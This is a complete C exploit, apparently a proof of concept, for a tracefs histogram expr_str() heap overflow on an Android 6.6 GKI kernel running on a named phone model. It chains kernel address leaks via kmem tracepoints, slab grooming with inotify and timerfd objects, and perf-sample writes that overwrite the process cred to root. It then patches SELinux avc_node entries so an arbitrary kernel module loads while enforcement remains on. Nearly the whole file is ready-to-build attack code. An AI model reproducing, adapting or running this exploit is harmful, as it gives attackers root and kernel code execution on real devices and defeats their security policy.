// expr_str_poc.c — tracefs histogram expr_str() kmalloc-256 overflow -> cred -> module load
// Target tested: HONOR WIN RT (AAK-AN00), Android 17, kernel
//   6.6.118-android15-8-g554929766a0d-abogki544555896-4k (arm64, 4K pages, GKI)
// Run from shell context (uid 2000, u:r:shell:s0; e.g. adb shell / Shizuku) with
//   the test module at /data/local/tmp/x.ko. SELinux stays Enforcing=1 throughout.
//
// Chain:
//   0. enable kmem tracepoints on kmem:rss_stat/trigger (tracefs), open trace_pipe_raw
//   1. prctl(PR_CAP_AMBIENT_CLEAR_ALL) -> prepare_creds() -> leak cred + tsec via kmem trace
//   R1. overflow adjacent perf_buffer (nr_pages=51), 136B sample write to cred
//       -> euid=0, full caps, SID stays shell
//   R2. finit_module(x.ko) -> -EPERM (SELinux capability check); leak avc_node A;
//       flip A via 24B sample write (flags=1 permissive) -> next finit_module -EACCES
//   R3. leak avc_node B (shell_data_file system:module_load); flip B
//       -> finit_module = 0 (module loaded, SELinux Enforcing=1)
//
// Build (aarch64 Android, bionic):  clang -O2 -o expr_str_poc expr_str_poc.c
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/inotify.h>
#include <sys/timerfd.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <unistd.h>

#define TR "/sys/kernel/tracing"
#define MAXK 8192
#define CAPS 0x1FFFFFFFFFFULL

struct krec { uint32_t type; int32_t pid; uint64_t call_site, ptr, bytes_req, bytes_alloc; };
static struct krec g_k[MAXK];
static int g_kn;
static int g_seen;
static int g_tid;
static int g_last256_pid; static uint64_t g_last256_ptr; static uint64_t g_last256_req; static uint64_t g_last256_cs;
static int trigger_fd = -1, synth_fd = -1, tracing_fd = -1, raw_fd = -1;
static int g_tr_on_saved = -1;
static int xko_fd = -1;

static uint64_t g_cred_addr, g_tsec_addr, g_V, g_B0_addr;
static uint64_t g_P_addr;
static void *g_perf_map;
static int g_perf_fd = -1;

static uint8_t g_name[278];
static int g_name_letter = 'J';
static const char *g_vars = "abcdefghijklmno";
static int g_var_idx = 0;
static int g_finit_errno = 0;

static uint32_t rd32(const uint8_t *p) { uint32_t v; memcpy(&v, p, 4); return v; }
static uint64_t rd64(const uint8_t *p) { uint64_t v; memcpy(&v, p, 8); return v; }
static int16_t rd16(const uint8_t *p) { uint16_t v; memcpy(&v, p, 2); return (int16_t)v; }

static void parse_page(const uint8_t *page, size_t len) {
    if (len < 16) return;
    uint64_t commit = rd64(page + 8);
    if (commit > len - 16) commit = len - 16;
    const uint8_t *data = page + 16;
    size_t off = 0;
    while (off + 4 <= commit) {
        uint32_t hdr = rd32(data + off);
        uint32_t type_len = hdr & 0x1F;
        const uint8_t *rec; size_t rlen, total;
        if (type_len == 0) {
            if (off + 8 > commit) break;
            total = 4 + (size_t)rd32(data + off + 4);
            if (total < 8 || off + total > commit) break;
            rec = data + off + 8; rlen = total - 8; off += total;
        } else if (type_len == 29) {
            if ((hdr >> 5) == 0 || off + 8 > commit) break;
            total = 4 + (size_t)rd32(data + off + 4);
            if (total < 4 || off + total > commit) break;
            off += total; continue;
        } else if (type_len == 30 || type_len == 31) {
            off += 8; continue;
        } else {
            total = (size_t)type_len * 4 + 4;
            if (off + total > commit) break;
            rec = data + off + 4; rlen = total - 4; off += total;
        }
        if (rlen >= 40) {
            uint32_t typ = (uint32_t)(uint16_t)rd16(rec);
            if (typ == 270 || typ == 269) {
                int32_t pid = (int32_t)rd32(rec + 4);
                uint64_t cs = rd64(rec + 8), ptr = rd64(rec + 16), req = rd64(rec + 24), alloc = rd64(rec + 32);
                g_seen++;
                if (alloc == 256) { g_last256_pid = pid; g_last256_ptr = ptr; g_last256_req = req; g_last256_cs = cs; }
                if (pid == g_tid && g_kn < MAXK) {
                    g_k[g_kn].type = typ; g_k[g_kn].pid = pid; g_k[g_kn].call_site = cs;
                    g_k[g_kn].ptr = ptr; g_k[g_kn].bytes_req = req; g_k[g_kn].bytes_alloc = alloc;
                    g_kn++;
                }
            }
        }
    }
}

static int drain(void) {
    g_kn = 0; g_seen = 0; g_last256_pid = -1; g_last256_ptr = 0; g_last256_req = 0; g_last256_cs = 0;
    uint8_t page[8192];
    for (;;) {
        ssize_t r = read(raw_fd, page, sizeof page);
        if (r <= 0) break;
        parse_page(page, (size_t)r);
    }
    return g_kn;
}

static int wr(int fd, const void *buf, size_t n) { return (int)write(fd, buf, n); }

static int read_file(const char *path, char *b, size_t n) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) { b[0] = 0; return -1; }
    ssize_t r = read(fd, b, n - 1); close(fd);
    if (r < 0) r = 0;
    b[r] = 0; return (int)r;
}

static int v_ok(uint64_t v) {
    uint8_t b[8]; memcpy(b, &v, 8);
    for (int i = 0; i < 8; i++)
        if (b[i] == 0x00 || b[i] == 0x09 || b[i] == 0x0a || b[i] == 0x0b ||
            b[i] == 0x0c || b[i] == 0x0d || b[i] == 0x20 || b[i] == 0x23) return 0;
    return 1;
}
static int v2_ok(uint64_t v) {
    uint8_t b[8]; memcpy(b, &v, 8);
    int ws = 0;
    for (int i = 0; i < 8; i++) {
        if (b[i] == 0x00 || b[i] == 0x0a || b[i] == 0x23) return 0;
        if (b[i] == 0x09 || b[i] == 0x0b || b[i] == 0x0c || b[i] == 0x0d || b[i] == 0x20) {
            if (i == 0) return 0;
            ws++;
        }
    }
    if (b[0] == 0x21) return 0;
    if (ws > 1) return 0;
    return 1;
}

static void make_name(uint8_t *name, uint8_t first) {
    memset(name, 'A', 278);
    name[0] = first;
    name[253] = name[254] = name[255] = name[256] = 0x01;
    name[277] = 0x33;
}

static int stage0(void) {
    printf("== 阶段 0：准备\n");
    char b[64];
    if (read_file(TR "/tracing_on", b, sizeof b) > 0) g_tr_on_saved = atoi(b);
    trigger_fd = open(TR "/events/kmem/rss_stat/trigger", O_WRONLY | O_APPEND | O_CLOEXEC);
    synth_fd = open(TR "/synthetic_events", O_WRONLY | O_APPEND | O_CLOEXEC);
    tracing_fd = open(TR "/tracing_on", O_WRONLY | O_CLOEXEC);
    raw_fd = open(TR "/per_cpu/cpu0/trace_pipe_raw", O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    xko_fd = open("/data/local/tmp/x.ko", O_RDONLY | O_CLOEXEC);
    printf("  fds trigger=%d synth=%d tracing=%d raw=%d xko=%d\n", trigger_fd, synth_fd, tracing_fd, raw_fd, xko_fd);
    if (trigger_fd < 0 || synth_fd < 0 || tracing_fd < 0 || raw_fd < 0 || xko_fd < 0) return -1;
    wr(tracing_fd, "1", 1);
    int r1 = wr(trigger_fd, "enable_event:kmem:kmalloc", 25);
    int r2 = wr(trigger_fd, "enable_event:kmem:kmem_cache_alloc", 34);
    printf("  enable_event: kmalloc=%d kmem_cache_alloc=%d\n", r1, r2);
    int tfd = open(TR "/per_cpu/cpu0/trace", O_WRONLY | O_TRUNC | O_CLOEXEC);
    if (tfd >= 0) close(tfd);
    drain();
    printf("  after clear: kn=%d seen=%d\n", g_kn, g_seen);
    int rx = wr(synth_fd, "x", 1);
    printf("  synth pre-write 'x' -> %d errno=%d (expect -1 EINVAL)\n", rx, errno);
    return 0;
}

static int stage1(void) {
    printf("== 阶段 1：cred/tsec 泄漏\n");
    for (int attempt = 0; attempt < 8; attempt++) {
        errno = 0; int r = prctl(47, 4, 0, 0, 0);
        if (r != 0) { printf("  prctl ret=%d errno=%d\n", r, errno); return -1; }
        drain();
        int ci = -1;
        for (int i = 0; i < g_kn; i++) {
            if (g_k[i].type == 269 && g_k[i].bytes_req == 184 && (g_k[i].call_site & 0x1FFFFFULL) == 0x38458ULL) { ci = i; break; }
        }
        if (ci < 0) { printf("  attempt %d: cred record not found (kn=%d)\n", attempt, g_kn); continue; }
        g_cred_addr = g_k[ci].ptr;
        uint64_t tsec = 0;
        for (int i = ci + 1; i < g_kn; i++) {
            if (g_k[i].type == 270 && g_k[i].bytes_req == 24) { tsec = g_k[i].ptr; break; }
        }
        uint64_t V = g_cred_addr - 0x68;
        printf("  attempt %d: cred=%#llx tsec=%#llx V=%#llx v_ok=%d\n", attempt,
               (unsigned long long)g_cred_addr, (unsigned long long)tsec, (unsigned long long)V, v_ok(V));
        if (tsec && v_ok(V)) { g_tsec_addr = tsec; g_V = V; return 0; }
    }
    return -1;
}

/* ---------- 槽位（inotify / fsnotify_group 216→256，close 同步 kfree） ---------- */
struct slabinfo { uint64_t base; int fd[32]; uint64_t addr[32]; };
static struct slabinfo g_slabs[512];
static int g_nslabs;
static int g_S = -1;
static int g_i = -1;
static int g_triple_fd[3];
static uint64_t g_triple_addr[3];
static int g_inofds[1024];
static int g_ninofds;

static struct slabinfo *slab_get(uint64_t base) {
    for (int i = 0; i < g_nslabs; i++) if (g_slabs[i].base == base) return &g_slabs[i];
    if (g_nslabs >= 512) return NULL;
    struct slabinfo *s = &g_slabs[g_nslabs++];
    memset(s, 0, sizeof *s);
    s->base = base;
    for (int i = 0; i < 32; i++) s->fd[i] = -1;
    return s;
}

static void ingest_slots(int newfd) {
    for (int i = 0; i < g_kn; i++) {
        if (g_k[i].bytes_alloc == 256 && g_k[i].bytes_req == 216 && (g_k[i].call_site & 0x1FFFFFULL) == 0x19f0b8ULL) {
            uint64_t base = g_k[i].ptr & ~0x1FFFULL;
            int idx = (int)((g_k[i].ptr & 0x1FFFULL) >> 8);
            struct slabinfo *s = slab_get(base);
            if (!s) continue;
            s->fd[idx] = newfd;
            s->addr[idx] = g_k[i].ptr;
        }
    }
}

static int find_triple(struct slabinfo *s, int *pi) {
    for (int i = 1; i <= 30; i++)
        if (s->fd[i - 1] >= 0 && s->fd[i] >= 0 && s->fd[i + 1] >= 0) { *pi = i; return 1; }
    return 0;
}

/* timerfd 燃烧器：timerfd_ctx 224→kmalloc-256（无实例上限）。
   烧穿碎片化的 partial slab，直到连续 16 个 timerfd 落在同一 slab（≈有大量空槽的 slab） */
static void burn_timerfds(void) {
    uint64_t cur_slab = 0; int run = 0; int burn = 0;
    for (;;) {
        int fd = timerfd_create(CLOCK_MONOTONIC, TFD_CLOEXEC | TFD_NONBLOCK);
        if (fd < 0) { printf("  burner timerfd err %s (burn=%d)\n", strerror(errno), burn); break; }
        drain();
        uint64_t tp = 0;
        for (int i = 0; i < g_kn; i++)
            if (g_k[i].bytes_alloc == 256 && g_k[i].bytes_req == 224 && (g_k[i].call_site & 0x1FFFFFULL) == 0x7ca64ULL)
                tp = g_k[i].ptr;
        if (!tp) continue;
        uint64_t base = tp & ~0x1FFFULL;
        if (base == cur_slab) run++; else { cur_slab = base; run = 1; }
        burn++;
        if (run >= 16) break;
        if (burn >= 4000) break;
    }
    printf("  burner: burn=%d slab=%#llx run=%d\n", burn, (unsigned long long)cur_slab, run);
}

static uint64_t last_inotify_ptr(void) {
    uint64_t p = 0;
    for (int i = 0; i < g_kn; i++)
        if (g_k[i].bytes_alloc == 256 && g_k[i].bytes_req == 216 && (g_k[i].call_site & 0x1FFFFFULL) == 0x19f0b8ULL)
            p = g_k[i].ptr;
    return p;
}

static int fill_and_probe(void) {
    g_nslabs = 0; g_S = -1; g_i = -1; g_ninofds = 0;
    burn_timerfds();
    for (int round = 0; round < 8; round++) {
        int found = 0;
        for (int it = 0; it < 200; it++) {
            int fd = inotify_init1(0);
            if (fd < 0) {
                printf("  inotify_init1 err %s (it=%d nslabs=%d ninofds=%d)\n", strerror(errno), it, g_nslabs, g_ninofds);
                return -1;
            }
            if (g_ninofds < 1024) g_inofds[g_ninofds++] = fd;
            drain();
            ingest_slots(fd);
            uint64_t lp = last_inotify_ptr();
            if (!lp) continue;
            uint64_t base = lp & ~0x1FFFULL;
            struct slabinfo *s = slab_get(base);
            if (!s) continue;
            int i;
            if (find_triple(s, &i)) {
                g_S = (int)(s - g_slabs); g_i = i;
                g_triple_fd[0] = s->fd[i - 1]; g_triple_fd[1] = s->fd[i]; g_triple_fd[2] = s->fd[i + 1];
                g_triple_addr[0] = s->addr[i - 1]; g_triple_addr[1] = s->addr[i]; g_triple_addr[2] = s->addr[i + 1];
                printf("  fill: round=%d it=%d slab=%#llx i=%d slots=(%#llx,%#llx,%#llx)\n", round, it,
                       (unsigned long long)base, i,
                       (unsigned long long)g_triple_addr[0], (unsigned long long)g_triple_addr[1],
                       (unsigned long long)g_triple_addr[2]);
                found = 1; break;
            }
        }
        if (!found) { printf("  no triple (round %d)\n", round); return -1; }
        int P = inotify_init1(0);
        if (P < 0) { printf("  probe inotify err %s\n", strerror(errno)); return -1; }
        if (g_ninofds < 1024) g_inofds[g_ninofds++] = P;
        drain();
        ingest_slots(P);
        uint64_t pp = last_inotify_ptr();
        uint64_t pbase = pp & ~0x1FFFULL;
        printf("  probe P fd=%d ptr=%#llx same_slab=%d\n", P, (unsigned long long)pp, pp && pbase == g_slabs[g_S].base);
        if (pp && pbase == g_slabs[g_S].base) {
            g_P_addr = pp;
            close(P);
            return 0;
        }
        printf("  probe P not in S — retry with new slab\n");
    }
    return -1;
}

static void close_round_fds(void) {
    int n = 0;
    for (int i = 0; i < g_ninofds; i++) {
        if (g_inofds[i] >= 0 && close(g_inofds[i]) == 0) n++;
        g_inofds[i] = -1;
    }
    printf("  close_round_fds: closed %d/%d\n", n, g_ninofds);
    g_ninofds = 0;
}

static int do_t1(const uint8_t *name);
static int six_step(const uint8_t *name, const char *var, uint64_t v8, int perf_fd);
static int run_faults(int nfaults, const uint64_t *regs14, int perf_fd, void *perf_map);

static int do_flip_round(int perf_fd, uint64_t node_addr) {
    if (g_name_letter > 'Z' || g_var_idx >= 15) { printf("  name/var 用尽\n"); return -1; }
    char letter = (char)g_name_letter++;
    char var[2] = { g_vars[g_var_idx++], 0 };
    make_name(g_name, (uint8_t)letter);
    printf("== flip round: NAME_%c var=%s target=%#llx V2=%#llx v2_ok=%d\n", letter, var,
           (unsigned long long)node_addr, (unsigned long long)(node_addr - 4), v2_ok(node_addr - 4));
    if (do_t1(g_name) != 0) return -1;
    if (fill_and_probe() != 0) return -1;
    if (six_step(g_name, var, node_addr - 4, perf_fd) != 0) return -1;
    uint64_t r24[15]; memset(r24, 0, sizeof r24); r24[0] = 1;
    if (run_faults(343, r24, perf_fd, g_perf_map) != 0) return -1;
    close_round_fds();
    return 0;
}

static int do_t1(const uint8_t *name) {
    char t1[305];
    memcpy(t1, "hist:keys=common_pid:", 21);
    memcpy(t1 + 21, name, 278);
    memcpy(t1 + 299, "=size", 5);
    t1[304] = 0;
    errno = 0;
    ssize_t w = write(trigger_fd, t1, 304);
    printf("  T1 write=%zd errno=%d (expect 304)\n", w, errno);
    return (w == 304) ? 0 : -1;
}

/* 6 步：close(i+1) → synth payload → close(i) → mmap → close(i-1) → T2；中间无其它 syscall */
static int six_step(const uint8_t *name, const char *var, uint64_t v8, int perf_fd) {
    close(g_triple_fd[2]);
    uint8_t payload[255];
    memcpy(payload, &v8, 8);
    memset(payload + 8, 'A', 182);
    payload[190] = ';';
    memset(payload + 191, 'A', 64);
    errno = 0;
    ssize_t w = write(synth_fd, payload, 255);
    int e1 = errno;
    close(g_triple_fd[1]);
    errno = 0;
    void *pm = mmap(NULL, 8192, PROT_READ, MAP_SHARED, perf_fd, 0);
    int e2 = errno;
    if (pm == MAP_FAILED) { printf("  mmap fail errno=%d\n", e2); return -1; }
    g_perf_map = pm;
    close(g_triple_fd[0]);
    char t2[305];
    int n = 0;
    memcpy(t2 + n, "hist:keys=common_pid:", 21); n += 21;
    memcpy(t2 + n, var, strlen(var)); n += (int)strlen(var);
    memcpy(t2 + n, "=3+$", 4); n += 4;
    memcpy(t2 + n, name, 278); n += 278;
    t2[n] = 0;
    errno = 0;
    ssize_t w2 = write(trigger_fd, t2, (size_t)n);
    int e3 = errno;
    drain();
    int e1_ok = 0, map_ok = 0;
    for (int i = 0; i < g_kn; i++) {
        if (g_k[i].bytes_alloc == 256 || g_k[i].bytes_alloc == 248) {
            if (g_k[i].bytes_req == 256 && g_k[i].ptr == g_triple_addr[0]) e1_ok = 1;
            if (g_k[i].bytes_req == 200 && g_k[i].ptr == g_P_addr) map_ok = 1;
        }
    }
    printf("  6step: synth=%zd/%d mmap=%p/%d T2=%zd/%d | E1@i-1(%#llx)=%s map@P(%#llx)=%s\n",
           w, e1, pm, e2, w2, e3,
           (unsigned long long)g_triple_addr[0], e1_ok ? "HIT" : "MISS",
           (unsigned long long)g_P_addr, map_ok ? "HIT" : "MISS");
    if (!(w2 == (ssize_t)n && e1_ok && map_ok)) { printf("  6step VERIFY FAILED\n"); return -1; }
    return 0;
}

/* ---------- fault 循环 ---------- */
struct fault_args { uint64_t r[15]; uint64_t base; uint64_t cnt; };
static struct fault_args g_fa;

__asm__(
".text\n"
".type fault_loop_asm, %function\n"
"fault_loop_asm:\n"
"  stp x19, x30, [sp, #-16]!\n"
"  mov x19, x0\n"
"  ldr x0, [x19, #0]\n"
"  ldr x1, [x19, #8]\n"
"  ldr x2, [x19, #16]\n"
"  ldr x3, [x19, #24]\n"
"  ldr x4, [x19, #32]\n"
"  ldr x5, [x19, #40]\n"
"  ldr x6, [x19, #48]\n"
"  ldr x7, [x19, #56]\n"
"  ldr x8, [x19, #64]\n"
"  ldr x9, [x19, #72]\n"
"  ldr x10, [x19, #80]\n"
"  ldr x11, [x19, #88]\n"
"  ldr x12, [x19, #96]\n"
"  ldr x13, [x19, #104]\n"
"  ldr x14, [x19, #112]\n"
"  ldr x15, [x19, #120]\n"
"  ldr x16, [x19, #128]\n"
"  mov x17, #4096\n"
"1:\n"
"  cbz x16, 2f\n"
"  str xzr, [x15]\n"
"  add x15, x15, x17\n"
"  subs x16, x16, #1\n"
"  b.ne 1b\n"
"2:\n"
"  ldp x19, x30, [sp], #16\n"
"  ret\n"
".size fault_loop_asm, .-fault_loop_asm\n"
);
extern void fault_loop_asm(struct fault_args *fa);

static void do_loop_and_unmap(void *map, size_t len) {
    fault_loop_asm(&g_fa);
    munmap(map, len);
}

static int run_faults(int nfaults, const uint64_t *regs14, int perf_fd, void *perf_map) {
    size_t flen = (size_t)nfaults * 4096;
    void *farea = mmap(NULL, flen, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (farea == MAP_FAILED) { printf("  farea mmap fail %s\n", strerror(errno)); return -1; }
    madvise(farea, flen, MADV_NOHUGEPAGE);
    memset(&g_fa, 0, sizeof g_fa);
    g_fa.base = (uint64_t)farea;
    g_fa.cnt = 0;
    void *dummy = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (dummy != MAP_FAILED) do_loop_and_unmap(dummy, 4096);
    (void)geteuid(); (void)getuid();
    memset(&g_fa, 0, sizeof g_fa);
    for (int i = 0; i < 15; i++) g_fa.r[i] = regs14[i];
    g_fa.base = (uint64_t)farea;
    g_fa.cnt = (uint64_t)nfaults;
    errno = 0;
    int r = ioctl(perf_fd, PERF_EVENT_IOC_ENABLE, 0);
    if (r == 0) do_loop_and_unmap(perf_map, 8192);
    int e = errno;
    printf("  faults(%d): ENABLE=%d/%d euid=%d uid=%d\n", nfaults, r, e, geteuid(), getuid());
    if (r != 0) return -1;
    return 0;
}

static int wait_gate(const char *name, int timeout_s) {
    char path[160];
    snprintf(path, sizeof path, "/data/local/tmp/%s", name);
    printf("== GATE: waiting for %s (timeout %ds)\n", path, timeout_s);
    int loops = timeout_s * 5;
    for (int i = 0; i < loops; i++) {
        struct stat st;
        if (stat(path, &st) == 0) { printf("  GATE GO after %d ms\n", i * 200); return 0; }
        usleep(200000);
    }
    printf("  GATE TIMEOUT\n");
    return -1;
}

/* 调 finit_module 并解析 72B avc_node 记录；返回 0x8800c 记录数，ptr 写入 out[] */
static int finit_and_leak(uint64_t *out, int maxout, int *n8800c, int *n8863c) {
    drain();
    errno = 0;
    int r = (int)syscall(SYS_finit_module, xko_fd, "", 0);
    int e = errno;
    g_finit_errno = e;
    printf("  finit_module -> %d errno=%d\n", r, e);
    drain();
    int c = 0, u = 0;
    for (int i = 0; i < g_kn; i++) {
        if (g_k[i].type == 269 && g_k[i].bytes_req == 72) {
            uint64_t low = g_k[i].call_site & 0x1FFFFFULL;
            printf("    avc72: ptr=%#llx cs=%#llx low21=%#llx\n",
                   (unsigned long long)g_k[i].ptr, (unsigned long long)g_k[i].call_site, (unsigned long long)low);
            if (low == 0x8800cULL && c < maxout) out[c++] = g_k[i].ptr;
            else if (low == 0x8863cULL) u++;
        }
    }
    if (n8800c) *n8800c = c;
    if (n8863c) *n8863c = u;
    return r;
}

static int open_perf(uint64_t regs_mask) {
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof attr);
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof attr;
    attr.config = PERF_COUNT_SW_PAGE_FAULTS;
    attr.sample_period = 1;
    attr.sample_type = PERF_SAMPLE_REGS_USER;
    attr.sample_regs_user = regs_mask;
    attr.disabled = 1;
    attr.exclude_kernel = 1;
    attr.exclude_hv = 1;
    errno = 0;
    int fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1, 0);
    printf("  perf_event_open(regs=%#llx) fd=%d errno=%d\n", (unsigned long long)regs_mask, fd, errno);
    return fd;
}

int main(int argc, char **argv) {
    (void)argc; (void)argv;
    g_tid = (int)syscall(SYS_gettid);
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(0, &set);
    if (sched_setaffinity(0, sizeof set, &set) != 0) printf("[warn] sched_setaffinity: %s\n", strerror(errno));
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("== route1 stage8 fast chain (tid=%d)\n", g_tid);
    if (stage0() != 0) goto out;
    if (stage1() != 0) goto out;

    int perf[12];
    perf[0] = open_perf(0x7fff);
    for (int i = 1; i < 12; i++) perf[i] = open_perf(0x1);
    for (int i = 0; i < 12; i++) if (perf[i] < 0) goto out;

    /* Round 1: cred 覆盖 */
    printf("== Round 1: cred 覆盖\n");
    {
        char letter = (char)g_name_letter++;
        char var[2] = { g_vars[g_var_idx++], 0 };
        make_name(g_name, (uint8_t)letter);
        printf("  NAME_%c var=%s\n", letter, var);
        if (do_t1(g_name) != 0) goto out;
        if (fill_and_probe() != 0) goto out;
        if (six_step(g_name, var, g_V, perf[0]) != 0) goto out;
        uint64_t r1[15]; memset(r1, 0, sizeof r1);
        r1[5] = r1[6] = r1[7] = CAPS; r1[14] = g_tsec_addr;
        if (run_faults(62, r1, perf[0], g_perf_map) != 0) goto out;
        if (geteuid() != 0) { printf("  Round1 FAILED euid=%d\n", geteuid()); goto out; }
        close_round_fds();
    }

    uint64_t nodeA = 0, V2A = 0, nodeB = 0, V2B = 0;
    {
        uint64_t nn[16]; int c = 0, u = 0;
        printf("== 触发节点 A\n");
        int r = finit_and_leak(nn, 16, &c, &u);
        printf("  node A: r=%d errno=%d n8800c=%d n8863c=%d\n", r, g_finit_errno, c, u);
        if (!(r == -1 && g_finit_errno == 1)) { printf("  节点 A 触发异常 — 停止\n"); goto out; }
        if (c < 1) { printf("  节点 A 未泄漏 — 停止\n"); goto out; }
        nodeA = nn[c-1]; V2A = nodeA - 4;
        printf("  nodeA=%#llx V2A=%#llx v2_ok=%d\n", (unsigned long long)nodeA, (unsigned long long)V2A, v2_ok(V2A));
        if (!v2_ok(V2A)) { printf("  V2A 不合法 — 停止\n"); goto out; }
    }

    int state = 0;   /* 0=need flip A, 1=need flip B, 2=success */
    int pidx = 1;
    for (int iter = 0; iter < 10 && state < 2; iter++) {
        if (pidx >= 12) { printf("  perf fd 用完 — 停止\n"); break; }
        uint64_t nn[16]; int c = 0, u = 0;
        if (state == 0) {
            if (do_flip_round(perf[pidx++], nodeA) != 0) { printf("  flip A round 失败 — 停止\n"); break; }
            printf("== verify A (iter %d)\n", iter);
            int r = finit_and_leak(nn, 16, &c, &u);
            printf("  verify A: r=%d errno=%d n8800c=%d n8863c=%d\n", r, g_finit_errno, c, u);
            if (r == -1 && g_finit_errno == 13) {
                if (c < 1) { printf("  node B 未泄漏 — 停止\n"); break; }
                nodeB = nn[c-1]; V2B = nodeB - 4;
                printf("  nodeB=%#llx V2B=%#llx v2_ok=%d\n", (unsigned long long)nodeB, (unsigned long long)V2B, v2_ok(V2B));
                if (!v2_ok(V2B)) { printf("  V2B 不合法 — 停止\n"); break; }
                state = 1;
            } else if (r == -1 && g_finit_errno == 1) {
                if (c < 1) { printf("  EPERM 且无新 nodeA — 停止\n"); break; }
                nodeA = nn[c-1]; V2A = nodeA - 4;
                printf("  nodeA 重建=%#llx V2A=%#llx v2_ok=%d\n", (unsigned long long)nodeA, (unsigned long long)V2A, v2_ok(V2A));
                if (!v2_ok(V2A)) { printf("  V2A 不合法 — 停止\n"); break; }
            } else { printf("  verify A 异常 — 停止\n"); break; }
        } else {
            if (do_flip_round(perf[pidx++], nodeB) != 0) { printf("  flip B round 失败 — 停止\n"); break; }
            printf("== verify B (iter %d)\n", iter);
            int r = finit_and_leak(nn, 16, &c, &u);
            printf("  verify B: r=%d errno=%d n8800c=%d n8863c=%d\n", r, g_finit_errno, c, u);
            if (r == 0) { state = 2; printf("  *** finit_module = 0 — SUCCESS ***\n"); }
            else if (r == -1 && g_finit_errno == 13) {
                if (c < 1) { printf("  EACCES 且无新 nodeB — 停止\n"); break; }
                nodeB = nn[c-1]; V2B = nodeB - 4;
                printf("  nodeB 重建=%#llx V2B=%#llx v2_ok=%d\n", (unsigned long long)nodeB, (unsigned long long)V2B, v2_ok(V2B));
                if (!v2_ok(V2B)) { printf("  V2B 不合法 — 停止\n"); break; }
            } else if (r == -1 && g_finit_errno == 1) {
                if (c < 1) { printf("  EPERM 且无新 nodeA — 停止\n"); break; }
                nodeA = nn[c-1]; V2A = nodeA - 4;
                printf("  nodeA 重建=%#llx V2A=%#llx v2_ok=%d\n", (unsigned long long)nodeA, (unsigned long long)V2A, v2_ok(V2A));
                if (!v2_ok(V2A)) { printf("  V2A 不合法 — 停止\n"); break; }
                state = 0;
            } else { printf("  verify B 异常 — 停止\n"); break; }
        }
    }

    if (state == 2) {
        char mb[2048];
        int n = read_file("/proc/modules", mb, sizeof mb);
        printf("  /proc/modules len=%d has_mini=%d\n", n, strstr(mb, "mini") != NULL);
        n = read_file("/sys/fs/selinux/enforce", mb, 64);
        if (n > 0) printf("  enforce=%s", mb);
    } else {
        printf("  chain 未完成 (state=%d)\n", state);
    }

out:
    printf("== cleanup: tracing_on 恢复 %d\n", g_tr_on_saved);
    if (trigger_fd >= 0) {
        wr(trigger_fd, "!enable_event:kmem:kmalloc", strlen("!enable_event:kmem:kmalloc"));
        wr(trigger_fd, "!enable_event:kmem:kmem_cache_alloc", strlen("!enable_event:kmem:kmem_cache_alloc"));
    }
    if (tracing_fd >= 0 && g_tr_on_saved >= 0) wr(tracing_fd, g_tr_on_saved ? "1" : "0", 1);
    printf("== done\n");
    return 0;
}
